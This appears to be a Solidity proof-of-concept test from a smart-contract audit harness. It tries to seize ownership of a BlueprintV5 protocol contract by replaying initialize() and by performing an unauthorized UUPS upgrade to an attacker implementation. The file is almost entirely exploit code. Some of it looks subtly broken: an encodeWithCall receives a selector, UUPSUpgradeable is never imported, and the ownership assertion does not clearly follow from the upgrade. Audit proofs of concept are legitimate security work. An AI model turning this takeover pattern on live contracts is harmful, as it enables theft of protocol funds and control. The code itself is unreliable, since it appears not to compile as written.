// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import {BlueprintV5} from "../src/BlueprintV5.sol";

// Tries to re-initialize / take over the already-initialized protocol.
contract InitReplayer_230_L02_r2 {
    function tryInit(address target) external {
        BlueprintV5(target).initialize();
    }
}

contract Exploit_230_L02_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xBEEF);

        // Variant 1: direct replay of initialize() after legitimate init
        bytes memory data = abi.encodeWithSignature("initialize()");
        vm.prank(attacker);
        bool ok1 = _bypass("reinitialize_after_legit_init", address(blueprint), data);

        // Variant 2: closest realistic takeover path — UUPS upgrade to attacker impl
        BlueprintV5 evil = new BlueprintV5();
        bytes memory upData = abi.encodeWithCall(UUPSUpgradeable.upgradeTo.selector, address(evil));
        vm.prank(attacker);
        bool ok2 = _bypass("attackerUUPSUpgrade", address(blueprint), upData);

        assertTrue(ok1 || ok2, "both re-init and upgrade paths were blocked");
        assertEq(blueprint.owner(), attacker, "ownership was not taken over");
    }
}

